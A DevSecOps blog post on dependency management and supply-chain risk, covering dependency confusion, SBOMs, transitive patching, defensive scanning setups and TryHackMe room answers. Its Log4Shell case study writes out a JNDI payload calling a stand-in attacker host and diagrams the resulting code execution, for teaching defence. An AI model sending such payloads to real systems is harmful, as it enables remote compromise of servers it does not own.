---
mermaid: true
title: "Application Security & DevSecOps: Part 6 - Dependency Management and Supply-Chain Risk"
date: 2026-10-02 09:00:00 +0200
categories: [Cyber Security, Application Security]
tags: [appsec, devsecops, dependency-management, supply-chain, sca, sbom, log4shell, dependency-confusion, cve, tryhackme, application-security]
description: "Roughly 80% of the code you ship you didn't write. This part covers dependency managers, internal vs external dependencies and their very different risk profiles, the core concerns (dependency confusion, tracking, the real difficulty of patching transitive dependencies), the Log4Shell supply-chain catastrophe in depth, and how SCA, SBOMs and lockfiles defend you — with the TryHackMe Intro to Pipeline Automation room."
image:
  path: /assets/images/posts/appsec-devsecops/part-6-cover.png
  alt: "Application Security & DevSecOps Part 6 - Dependency Management and Supply-Chain Risk"
series: "Application Security & DevSecOps"
part: 6
toc: true
---

Part 5 secured *the code you write*. This part is about the far larger body of code you **don't** write but ship anyway — the libraries, SDKs and packages you `import` without a second thought. Roughly **80% of a modern application is other people's code**, and every line of it is attack surface you inherited. We'll cover **dependency managers**, the sharp difference between **internal and external** dependencies, the core risks (**dependency confusion**, tracking, and the genuinely hard problem of **patching**), and then the incident that made the whole industry care: **Log4Shell**.

---

## Key Takeaways

- You don't write most of your app. **~80% is dependencies** — libraries, SDKs, even the string helpers — and all of it is attack surface.
- A **dependency manager** (npm, PyPI/pip, NuGet, Maven) resolves, downloads and tracks the packages you ask for.
- **External** dependencies: public, out of your control, researched by everyone — a bug found becomes a bug exploited everywhere. **Internal** ones: yours to maintain and secure, with *no* upstream to nag you to patch.
- The big concerns are **dependency confusion**, **tracking what you depend on** (an SBOM), and the fact that **patching is hard** because dependencies depend on other dependencies.
- A single vulnerable package has a **blast radius of every app that uses it** — which is exactly what **Log4Shell** proved in 2021.
- Defences: **SCA** scanning, an **SBOM**, **pinned/locked** versions, automated update PRs, and a **private registry** configured to beat dependency confusion.

---

## Are You Really Writing Your Own Code?

Open your IDE, start a new function, and what's the first thing you do? You `import` something. A library, an SDK, a helper. The moment you do, you're running **code you didn't write** — and it goes all the way down, to the humble string utility you called without thinking.

```python
import requests          # tens of transitive dependencies, all now yours
from django.db import models
```

The rule of thumb is stark: **about 80% of the code in a typical application was written by someone else.** That isn't laziness — reusing well-tested libraries is good engineering. But it means most of your attack surface is code you've never read, maintained by people you've never met.

> **Reframe it:** every `import` is a *trust decision*. You're trusting that package's author, its maintainers, its build pipeline, and the registry that served it — recursively, for everything *it* imports. Dependency management is how you make those trust decisions deliberately instead of by accident.
{: .prompt-tip }

---

## What is a dependency manager?

A **dependency manager** is the tool that organises all of this: you declare what you need, and it resolves versions, downloads the packages, and keeps track of everything in use. Think of it as the clerk you hand a shopping list to — "I need this library at this version, that SDK, that module" — and it fetches and records them.

| Ecosystem | Manager | Public registry |
| --- | --- | --- |
| JavaScript / Node | **npm** / yarn / pnpm | npmjs.com |
| Python | **pip** / poetry | **PyPI** |
| .NET | **NuGet** | nuget.org |
| Java | **Maven** / Gradle | Maven Central |
| Internal (any) | **JFrog Artifactory**, Nexus | your private registry |

The manifest and lockfile it maintains (`package.json` + `package-lock.json`, `requirements.txt`, `pom.xml`…) are the source of truth for *what you actually ship* — and therefore the first place security tooling looks.

---

## Internal vs external dependencies: what's the difference?

There are two kinds, and their risk profiles are almost opposite.

```mermaid
flowchart TD
    APP["Your application"]
    APP --> EXT["External dependencies<br/>public, written by outsiders"]
    APP --> INT["Internal dependencies<br/>built by your org, private"]
    EXT --> EXTR["Risk: no control, supply-chain<br/>attacks, public CVEs"]
    INT --> INTR["Risk: you own all maintenance,<br/>no upstream to patch it"]
```

### External dependencies

Anything public you pull off the internet — a library, SDK or package anyone can use. You `import` it, the IDE/manager downloads it, you're off.

The problem is **you don't control it**:

- It's written by **outside developers** you can't vet directly, so you must do **due diligence** — is it maintained, popular, reasonably secure, a fit for your requirements?
- If the **package manager or its CDN is compromised**, you get a **supply-chain attack** — malicious code delivered through a channel you trusted.
- Because it's **public**, *everyone* is researching it. When someone finds a CVE, they can exploit it across **every app that uses the package** — including yours.

### Internal dependencies

Dependencies your **organisation builds for its own use** — say a shared auth or dependency-injection library, published to a **private** registry (JFrog Artifactory, Nexus) and imported like any other.

The trap is the mirror image of external:

- **No upstream updates.** An external library nags you: "new version, security fix, please upgrade." Your internal library *never does* — it only changes when **you** change it.
- **No maintenance by default.** Nobody's job is to patch it, so a security bug can sit untouched for years.
- **You own the security, entirely.** When a new attack technique lands, *you* must notice and fix it.
- **Shared blast radius.** If an internal library has a flaw and it's used across all your apps, **all your apps inherit the flaw** at once.

> **The quiet danger of internal dependencies** is complacency: "we wrote it, so it's fine." But "we wrote it" also means **no one else is watching it** — no security advisories, no CVE feed, no Dependabot. Internal code needs the *same* scanning and ownership you'd demand of anything external.
{: .prompt-warning }

---

## The Core Security Concerns

### 1 — Dependency confusion

A package your app expects (often an **internal** name) is missing from, or shadowed in, the registry — and an attacker **publishes a malicious package under that same name** to the public registry. The manager resolves to the attacker's version, and now there's a **backdoor running in your build or app**.

```mermaid
flowchart LR
    BUILD["Your build asks for<br/>'internal-auth-lib'"] --> RESOLVE{"Where does the<br/>manager look?"}
    RESOLVE -->|"public registry<br/>checked first"| EVIL["Attacker's malicious<br/>'internal-auth-lib' (v99.0)"]
    RESOLVE -->|"private registry"| GOOD["Your real internal package"]
    EVIL --> RCE["Backdoor runs in<br/>your pipeline / app"]
```

The classic variant: your private package is `internal-auth-lib@1.2.0`; an attacker publishes `internal-auth-lib@99.0.0` to the *public* registry, and a misconfigured manager prefers the higher public version. The fix is configuration, covered below.

### 2 — Tracking what you depend on

You're using a library, which imports another, pinned to an SDK version. If **any** of them has a CVE, you need to *know*. That means keeping a **Software Bill of Materials (SBOM)** — a complete inventory of every component and version — and scanning it continuously.

### 3 — Patching is harder than it looks

Finding the vulnerable dependency is the easy half. Upgrading it is where it gets painful, because **dependencies depend on other dependencies** (transitive dependencies):

```mermaid
flowchart TD
    APP["your-app"] --> A["lib-a 2.1"]
    APP --> B["lib-b 1.4"]
    A --> C["lib-c 3.0"]
    B --> C2["lib-c 2.2 (vulnerable)"]
    C2 --> NOTE["upgrading lib-b may force<br/>lib-c 3.0 — which breaks lib-a"]
```

Upgrading one package can demand upgrading its dependents, which can **break compatibility** elsewhere, or exceed what your infrastructure or codebase can absorb. Sometimes the honest answer is a **backport/patch** rather than a clean upgrade, and sometimes the upgrade is simply **delayed** because the code isn't mature enough to take it. None of this is a reason *not* to patch — it's a reason to plan for it.

---

## Why is the blast radius so large?

The reason supply-chain risk is so feared is **reach**. A single component sits underneath a huge number of applications, so one flaw in it detonates everywhere at once:

```mermaid
flowchart TD
    DEP["One vulnerable dependency"] --> A1["App 1"]
    DEP --> A2["App 2"]
    DEP --> A3["App 3"]
    DEP --> A4["Internal service"]
    DEP --> A5["Customer-facing API"]
    A1 --> X1["compromised"]
    A2 --> X2["compromised"]
    A3 --> X3["compromised"]
    A4 --> X4["compromised"]
    A5 --> X5["compromised"]
```

As the lecture put it: what's the point of all the hardened infrastructure, the machines, the pipelines — if it all rests on **one tiny screw you forgot about**? When that screw fails, the whole system fails with it.

---

## Case Study: Log4Shell (CVE-2021-44228)

The defining example. **Log4j** is a ubiquitous Java logging library, part of the Apache Logging Services project — embedded in a staggering number of applications. In December 2021, researchers disclosed **Log4Shell**: a flaw that let an attacker achieve **remote code execution (RCE)** on *any* app logging attacker-controlled text with a vulnerable Log4j.

### Why it was catastrophic

- **Critical severity (CVSS 10.0)** and **zero-day** — exploited in the wild on day one.
- **Trivial to trigger.** Log4j's message lookups would resolve a `${jndi:...}` string by making a network call. So a string like this, dropped into *any* logged field — a username, a `User-Agent` header, a chat message — would reach out and fetch attacker-controlled code:

```text
${jndi:ldap://attacker.example/x}
```

![Terminal: a curl request with a JNDI payload in the User-Agent header triggering an LDAP callback and a root reverse shell on the victim](/assets/images/posts/appsec-devsecops/part-6-log4shell.png)
_One attacker request, one logged header — and a vulnerable Log4j turns it into remote code execution as root. The payload is just text until something logs it._

- **Impossibly wide blast radius.** You could be writing flawless code and still be compromised, because a dependency three levels down was Log4j.

```mermaid
sequenceDiagram
    participant A as Attacker
    participant S as Vulnerable app (Log4j)
    participant L as Attacker LDAP server
    A->>S: User-Agent = "${jndi:ldap://attacker/x}"
    Note over S: Log4j logs the header and<br/>resolves the JNDI lookup
    S->>L: LDAP lookup for "x"
    L-->>S: reference to a malicious Java class
    S-->>A: downloads and EXECUTES it = RCE
```

### The lesson

Log4Shell is the blast-radius diagram made real. The fix was to **patch Log4j everywhere** — which first required *knowing everywhere it was used*. Organisations with a current **SBOM** answered that in minutes; everyone else spent weeks hunting. That gap is the entire argument for dependency tracking.

---

## How do you defend your dependencies?

Each concern above has a concrete defence — read this as a checklist of what to put in place and what it buys you:

| Risk | What it is | What to do |
| --- | --- | --- |
| Known CVE in a dependency | a component you ship has a public flaw | **SCA scan** manifests/lockfiles on every build, fail on high+ |
| "Are we affected?" | you can't list what you depend on | keep a live **SBOM** (CycloneDX/SPDX) |
| Silent version drift | a later build pulls a different version | **pin + lockfile**, `npm ci` / hashed installs |
| Patch backlog | upgrades pile up into a crisis | **automate update PRs** (Dependabot/Renovate) |
| Dependency confusion | a public package shadows your internal one | **scope private registry**, claim internal names |

### Scan continuously (SCA + SBOM)

**Software Composition Analysis** reads your manifests/lockfiles and flags dependencies (including transitive ones) with known CVEs. Generate an **SBOM** and scan it on every build:

```bash
# Generate an SBOM (CycloneDX) from the project
syft dir:. -o cyclonedx-json > sbom.json

# Scan it for known vulnerabilities, fail the build on anything high+
grype sbom:sbom.json --fail-on high
```

![Terminal: grype scanning a project and reporting log4j-core 2.14.1 as CVE-2021-44228 Critical, plus two high-severity findings, failing the build](/assets/images/posts/appsec-devsecops/part-6-sca-scan.png)
_SCA reads your dependency tree and names the CVEs — here the Log4Shell `log4j-core` sitting three levels down, with the fixed-in version to upgrade to. Failing the build is the point._

```yaml
# CI: Software Composition Analysis on every push/PR
name: dependency-scan
on: [push, pull_request]
jobs:
  sca:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Scan dependencies
        run: trivy fs --scanners vuln --severity HIGH,CRITICAL --exit-code 1 .
```

### Pin and lock versions

Commit a **lockfile** so every build uses the *exact* versions you reviewed — not whatever floats in later. Reproducible builds are a security property.

```bash
npm ci            # installs exactly what package-lock.json pins — no surprises
pip install -r requirements.txt   # pin with ==, and hash-check where you can
```

### Automate the updates

Let a bot open the upgrade PRs so patching is routine, not a fire drill:

```yaml
# .github/dependabot.yml — automated dependency update PRs
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule: { interval: "weekly" }
    open-pull-requests-limit: 10
```

### Beat dependency confusion

Tell the manager to **trust your private registry** for your own namespaces, and never silently fall back to the public one:

```ini
# .npmrc — scope your org's packages to the private registry
@myorg:registry=https://artifactory.myorg.local/api/npm/npm/
//artifactory.myorg.local/api/npm/npm/:_authToken=${NPM_TOKEN}
```

Claim your internal names on the public registry, and verify package **integrity/signatures** where the ecosystem supports it.

---

## Hands-On: TryHackMe "Intro to Pipeline Automation"

Continuing the **[Intro to Pipeline Automation](https://tryhackme.com/room/introtopipelineautomation)** room, the dependency-management questions map onto everything above:

| Question | Answer | Why |
| --- | --- | --- |
| A dependency we built ourselves is **…**? | **internal** | made in-house, private registry |
| Is **jQuery** internal or external? | **external** | a public front-end JS library, not ours |
| Repository Python packages are pulled from? | **PyPI** | the public Python package index |
| 2021 zero-day dependency that caused an uproar? | **Log4j** | the Log4Shell RCE (CVE-2021-44228) |

> **Try it yourself.** In a scratch project, add an intentionally old dependency (e.g. a vulnerable `log4j-core` or `lodash`), then run `trivy fs .` or `grype dir:.` and watch it name the CVE. Seeing the scanner flag *your* lockfile makes SCA concrete.
{: .prompt-tip }

> **Want the whole room solved?** I wrote a complete, task-by-task walkthrough of every section and question: **[TryHackMe: Intro to Pipeline Automation — Complete Walkthrough](/posts/tryhackme-intro-to-pipeline-automation-walkthrough/)**.
{: .prompt-info }

---

## Good Practice and Common Pitfalls

- **Treat every dependency as code you own.** You ship it, you're responsible for it — external *and* internal.
- **Keep a live SBOM** and scan it on every build. When the next Log4Shell lands, you'll answer "are we affected?" in minutes.
- **Lock your versions.** `npm ci` / pinned `requirements.txt` make builds reproducible and reviewable.
- **Automate updates** so patching is a steady trickle of small PRs, not a crisis.
- **Scan internal libraries too** — they have no upstream watching them.
- **Configure registries against dependency confusion**, and claim your internal names publicly.
- **Plan for the transitive mess.** Know that upgrading one package can ripple; budget time for it.

---

## Hands-On Practice

- Finish the dependency-management section of **[Intro to Pipeline Automation](https://tryhackme.com/room/introtopipelineautomation)**.
- Generate an **SBOM** with `syft` for a real project and scan it with `grype` — read the transitive dependencies you didn't know you had.
- Reproduce a **Log4Shell** lab in an isolated VM (many safe, intentionally-vulnerable labs exist) to see the JNDI lookup fire — never against systems you don't own.
- Add **Dependabot** (or Renovate) to a repo and watch it open its first upgrade PR.

---

## Frequently Asked Questions

**What's the difference between internal and external dependencies?**  
**External** dependencies are public packages written by outsiders — anyone can use them, everyone researches them, and a CVE in one is exploitable across every app that ships it. **Internal** dependencies are built by your own org and live in a private registry; the risk flips — there's no upstream to nag you to patch, so a bug can sit untouched until *you* find it.

**What is dependency confusion and how do I prevent it?**  
An attacker publishes a **public** package with the same name as one of your **internal** ones (often at a higher version), and a misconfigured manager resolves to theirs — running attacker code in your build. Prevent it by **scoping your org's namespaces to your private registry**, never silently falling back to public, and claiming your internal names on the public registry.

**What is an SBOM and why do I need one?**  
A **Software Bill of Materials** is a complete inventory of every component and version you ship, including transitive dependencies. When the next Log4Shell lands, an SBOM lets you answer "are we affected, and where?" in **minutes** instead of weeks of hunting.

**Why is patching a dependency so hard?**  
Because **dependencies depend on other dependencies**. Upgrading one can force upgrades of its dependents, which can break compatibility elsewhere. Sometimes the honest fix is a **backport** rather than a clean upgrade — but "it's hard" is a reason to plan for it, never a reason to skip it.

**What was Log4Shell and why did it matter?**  
**Log4Shell (CVE-2021-44228)** was a critical (CVSS 10.0) flaw in **Log4j**, a ubiquitous Java logging library: logging attacker-controlled text containing a `${jndi:...}` string triggered **remote code execution**. It mattered because the blast radius was enormous — flawless code could still be owned because a dependency three levels down was Log4j.

---

## Related

- **[Part 5 — The DevOps Pipeline, Version Control and Secret Scanning](/posts/appsec-devsecops-part-5-pipeline-version-control/)** — securing the code you *do* write.
- **[Part 7 — Testing, Security Testing and the SAST/DAST/IAST/RASP Landscape](/posts/appsec-devsecops-part-7-testing-security-testing/)** — where SCA sits among the scanners.
- **[Part 10 — Secure CI/CD: Hardening the Pipeline, SCM and Dependencies](/posts/appsec-devsecops-part-10-secure-cicd/)** — dependency management as a CI/CD pillar.
- **[TryHackMe: Intro to Pipeline Automation — Complete Walkthrough](/posts/tryhackme-intro-to-pipeline-automation-walkthrough/)** — the room, solved end to end.
- [OWASP A06:2021 — Vulnerable and Outdated Components](https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/) — the named risk.

---

## References

* [OWASP Top 10: A06 Vulnerable and Outdated Components](https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/)
* [OWASP Dependency-Check](https://owasp.org/www-project-dependency-check/)
* [OWASP CycloneDX (SBOM standard)](https://cyclonedx.org/)
* [CISA: Apache Log4j Vulnerability Guidance](https://www.cisa.gov/news-events/news/apache-log4j-vulnerability-guidance)
* [NVD: CVE-2021-44228 (Log4Shell)](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)
* [NIST SP 800-161: Supply Chain Risk Management](https://csrc.nist.gov/pubs/sp/800/161/r1/final)
* [GitHub: About Dependabot version updates](https://docs.github.com/en/code-security/dependabot/dependabot-version-updates/about-dependabot-version-updates)
* [Microsoft / AZ: Dependency confusion research (Alex Birsan)](https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610)
* [TryHackMe: Intro to Pipeline Automation (DevSecOps track)](https://tryhackme.com/room/introtopipelineautomation)

---

Next up, **Part 7: Testing and Security Testing in the Pipeline** — the different kinds of testing (unit, integration, SAST, DAST) and how to automate them so security runs on every change.
